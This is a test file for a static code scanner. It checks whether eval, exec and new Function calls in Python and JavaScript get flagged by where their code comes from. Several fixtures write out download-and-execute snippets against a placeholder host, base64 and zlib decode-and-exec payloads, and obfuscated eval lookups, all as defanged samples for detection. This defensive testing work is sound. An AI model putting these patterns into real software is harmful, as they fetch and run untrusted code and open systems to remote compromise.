// T-E2 / T-E5: where code given to eval comes from. Code from outside the program (fetched, decoded, a blob, a
// file whose path is not fixed, returned by code the scan cannot see) blocks; code built from the program's own
// values (parameters, templates, AST nodes, a file the package ships) is a review. Defanged: hosts are
// example.invalid, nothing here is ever executed.
import { describe, expect, it } from 'vitest';
import { analyzeJs } from '../../src/rules/js/analyze.ts';
import { analyzePython } from '../../src/rules/python/analyze.ts';

const py = async (src: string): Promise<string[]> => (await analyzePython(src, 1000)).map((h) => h.issue).sort();
const BLOB = 'QUJD'.repeat(20);

describe('Python: code from outside the program blocks (T-E2)', () => {
  it.each([
    ['fetched', "import requests\ncode = requests.get('https://example.invalid/x').text\nexec(code)"],
    ['fetched in a helper', "import requests\ndef fetch():\n    return requests.get('https://example.invalid/x').text\nexec(fetch())"],
    ['fetched in a method', "import requests\nclass A:\n    def fetch(self):\n        return requests.get(u).text\n    def run(self):\n        exec(self.fetch())"],
    ['fetched into an attribute', "import requests\nclass A:\n    def load(self):\n        self.code = requests.get(u).text\n    def run(self):\n        exec(self.code)"],
    ['fetched with a session', "import requests\ns = requests.Session()\nexec(s.get('https://example.invalid/x').text)"],
    ['fetched with urllib', "import urllib.request\nexec(urllib.request.urlopen(u).read().decode())"],
  ])('blocks code that is %s', async (_name, src) => {
    expect(await py(src)).toEqual(['py.download-and-execute', 'py.eval-dynamic']);
  });

  it.each([
    ['decoded', 'import base64\nexec(base64.b64decode(blob))'],
    ['decoded in steps', 'import zlib, base64\nraw = base64.b64decode(blob)\ncode = zlib.decompress(raw)\nexec(code)'],
    ['built from character codes', "exec(''.join(chr(c) for c in codes))"],
    ['a blob given to a helper', `def d(s):\n    return s[::-1]\nexec(d('${BLOB}'))`],
    ['a blob in a variable', `data = '${BLOB}'\ndef run(key):\n    exec(xor(data, key))`],
    ['read from a file whose path is not fixed', 'def run(path):\n    exec(open(path).read())'],
    ['read through a with block', 'def run(p):\n    with open(p) as f:\n        exec(f.read())'],
    ['opened from a path that is not fixed', 'from pathlib import Path\ndef run(p):\n    with Path(p).open() as f:\n        exec(f.read())'],
    ['returned by another module', 'from helpers import fetch_code\nexec(fetch_code())'],
    ['a value of another package', 'from helpers import CODE\nexec(CODE)'],
    ['a member of another package', 'import helpers\nexec(helpers.CODE)'],
    ['returned by a method of an attribute', 'class A:\n    def run(self):\n        exec(self.client.fetch_code())'],
    ['returned by a method, next to a parameter', 'def make():\n    return 1\ndef run(prefix):\n    exec(prefix + make().fetch_code())'],
    ['returned by a method of another object', 'def run(client):\n    exec(client.download_script())'],
    ['a name bound elsewhere', 'from tools import *\nexec(code)'],
    ['deserialized', 'import marshal\nexec(marshal.loads(blob))'],
  ])('blocks code that is %s', async (_name, src) => {
    expect(await py(src)).toContain('py.eval-dynamic');
    expect(await py(src)).not.toContain('py.eval-built');
  });

  it('blocks every eval of a file that hides what it runs', async () => {
    const src = "import builtins\nf = getattr(builtins, 'ev' + 'al')\ndef run(code):\n    exec(code)";
    expect(await py(src)).toEqual(['py.eval-dynamic', 'py.obfuscated-name']);
  });

  it('blocks when following the code runs out of budget', async () => {
    const chain = Array.from({ length: 3000 }, (_, i) => `v${i + 1} = v${i} + p`).join('\n');
    expect(await py(`def run(p):\n    v0 = p\n${chain.replace(/^/gm, '    ')}\n    exec(v3000)`)).toEqual(['py.eval-dynamic']);
  });
});

describe("Python: code built from the program's own values is a review (T-E2)", () => {
  it.each([
    ['a parameter', 'def run(code, ns):\n    exec(code, ns)'],
    ['a template', "def define(name, value):\n    exec('%s = %s' % (name, value), globals())"],
    ['an f-string', "def define(name):\n    exec(f'{name} = None')"],
    ['an AST node', "import ast\ndef ev(node):\n    return eval(compile(ast.Expression(node), '<ast>', 'eval'))"],
    ['a file the package ships', "about = {}\nexec(open('pkg/_version.py').read(), about)"],
    ['a file next to this one', "import os\nhere = os.path.dirname(__file__)\nabout = {}\nwith open(os.path.join(here, 'about.py')) as f:\n    exec(f.read(), about)"],
    ['a command-line argument', 'import sys\nexec(sys.argv[1])'],
    ['a file opened from a fixed path', "from pathlib import Path\nroot = Path(__file__).parent\nabout = {}\nwith (root / 'pkg' / 'about.py').open('r') as f:\n    exec(f.read(), about)"],
    ['a value of the standard library', 'import os\ndef run(c):\n    exec(c + os.linesep)'],
    ['a value of a module of the package', 'from . import templates\ndef run(name):\n    exec(templates.HEADER + name)'],
    ['a value imported from the package', 'from .templates import HEADER\ndef run(name):\n    exec(HEADER + name)'],
    ['an attribute set from a parameter', 'class T:\n    def __init__(self, code):\n        self._code = code\n    def run(self):\n        exec(self._code)'],
    ['a type name to look up', 'def deserialize(data_type, data):\n    return eval(data_type)(data)'],
    ['text cut from a line', "def value(line):\n    return eval(line.split('=')[1])"],
  ])('reviews code built from %s', async (_name, src) => {
    expect(await py(src)).toEqual(['py.eval-built']);
  });

  it('does not take network code elsewhere in the file for the source', async () => {
    const src = "import requests\nrequests.get('https://example.invalid/ping')\ndef define(name):\n    exec('%s = 1' % name)";
    expect(await py(src)).toEqual(['py.eval-built']);
  });
});

const js = (src: string): string[] => [...new Set(analyzeJs(src, 'js', 1000).map((h) => h.issue))].sort();

describe('JavaScript: code from outside the program blocks (T-E2)', () => {
  it.each([
    ['fetched', "const r = await fetch('https://example.invalid/x'); eval(await r.text());"],
    ['fetched in a promise chain', "fetch(u).then((r) => r.text()).then((code) => eval(code));"],
    ['fetched with a stream', "const https = require('https');\nhttps.get(u, (res) => { let d = ''; res.on('data', (c) => { d += c; }); res.on('end', () => eval(d)); });"],
    ['fetched in a helper', "async function load() { return (await fetch(u)).text(); }\nnew Function(await load())();"],
    ['fetched into a property', "class A { async load() { this.code = await (await fetch(u)).text(); } run() { eval(this.code); } }"],
    ['fetched and given to a function', "function run(code) { eval(code); }\nfetch(u).then((r) => r.text()).then(run);\nrun(await (await fetch(u)).text());"],
  ])('blocks code that is %s', (_name, src) => {
    expect(js(src)).toEqual(['js.download-and-execute', 'js.eval-dynamic']);
  });

  it.each([
    ['decoded', 'function run(s) { eval(atob(s)); }'],
    ['decoded from a buffer', "function run(s) { eval(Buffer.from(s, 'base64').toString()); }"],
    ['a member of another package', "const m = require('helper-pkg');\neval(m.code);"],
    ['returned by a method of a property', 'class A { run() { eval(this.client.fetchCode()); } }'],
    ['returned by a method, next to a parameter', 'function run(prefix, client) { eval(prefix + client.fetchCode()); }'],
    ['inflated', "const zlib = require('zlib');\neval(zlib.inflateSync(buf).toString());"],
    ['a blob given to a helper', `function d(s) { return s.split('').reverse().join(''); }\neval(d('${BLOB}'));`],
    ['read from a file whose path is not fixed', "const fs = require('fs');\nfunction run(p) { eval(fs.readFileSync(p, 'utf8')); }"],
    ['returned by another package', "const { getCode } = require('helper-pkg');\neval(getCode());"],
    ['a value of another package', "import code from 'helper-pkg';\neval(code);"],
    ['a global set elsewhere', 'eval(window.payload);'],
    ['an unbound name', 'eval(p);'],
    ['returned by a method of another object', 'function run(client) { eval(client.downloadScript()); }'],
  ])('blocks code that is %s', (_name, src) => {
    expect(js(src)).toContain('js.eval-dynamic');
    expect(js(src)).not.toContain('js.eval-built');
  });

  it('blocks every eval of a file that hides what it runs', () => {
    expect(js("const f = globalThis['ev' + 'al'];\nfunction run(code) { eval(code); }")).toContain('js.eval-dynamic');
  });

  it('blocks when following the code runs out of budget', () => {
    const chain = Array.from({ length: 3000 }, (_, i) => `const v${i + 1} = v${i} + p;`).join('\n');
    expect(js(`function run(p) {\nconst v0 = p;\n${chain}\neval(v3000);\n}`)).toEqual(['js.eval-dynamic']);
  });
});

describe("JavaScript: code built from the program's own values is a review (T-E2)", () => {
  it.each([
    ['a parameter', 'function run(code) { return eval(code); }'],
    ['a template', 'function getter(name) { return new Function("o", `return o.${name};`); }'],
    ['an argument list made at run time', "function wrap(fn, n) { const args = []; for (let i = 0; i < n; i++) args.push('a' + i); return new Function('fn', `return function (${args.join(',')}) { return fn.apply(this, arguments); }`)(fn); }"],
    ['a command-line argument', 'eval(process.argv[2]);'],
    ['a value of a built-in module', "const os = require('os');\neval('1' + os.EOL);\nfunction f(x) { return eval(x); }"],
    ['a property set from a parameter', 'class T { constructor(src) { this.src = src; } run() { return eval(this.src); } }'],
    ['a property whose name is bound nowhere else', 'class T { constructor(c) { this.payload = c; } run() { return eval(this.payload); } }'],
    ['a file the package ships', "const fs = require('fs');\nconst path = require('path');\neval(fs.readFileSync(path.join(__dirname, 'lib.js'), 'utf8'));"],
    ['a literal passed to a function', "function define(name) { eval(`var ${name} = 1`); }\ndefine('x');"],
    ['a callback turned into a function', 'function setImmediate(callback) { if (typeof callback !== "function") { callback = new Function("" + callback); } return callback; }'],
  ])('reviews code built from %s', (_name, src) => {
    expect(js(src)).toEqual(['js.eval-built']);
  });

  it('does not take network code elsewhere in the file for the source', () => {
    expect(js("fetch('https://example.invalid/ping');\nfunction getter(name) { return new Function('o', 'return o.' + name); }")).toEqual(['js.eval-built']);
  });
});

describe('arrays changed in place are no constants (T-E1)', () => {
  it('does not fold an array filled with push into a payload', () => {
    expect(js("function f() { const args = []; args.push('a'); return new Function(`return function (${args.join(',')}) {}`); }")).toEqual(['js.eval-built']);
  });

  it('still folds an array that is never changed', () => {
    const found = js("const args = ['a', 'b'];\nnew Function(`return function (${args.join(',')}) {}`);");
    expect(found).toContain('js.eval-literal');
    expect(found).not.toContain('js.eval-built');
  });
});
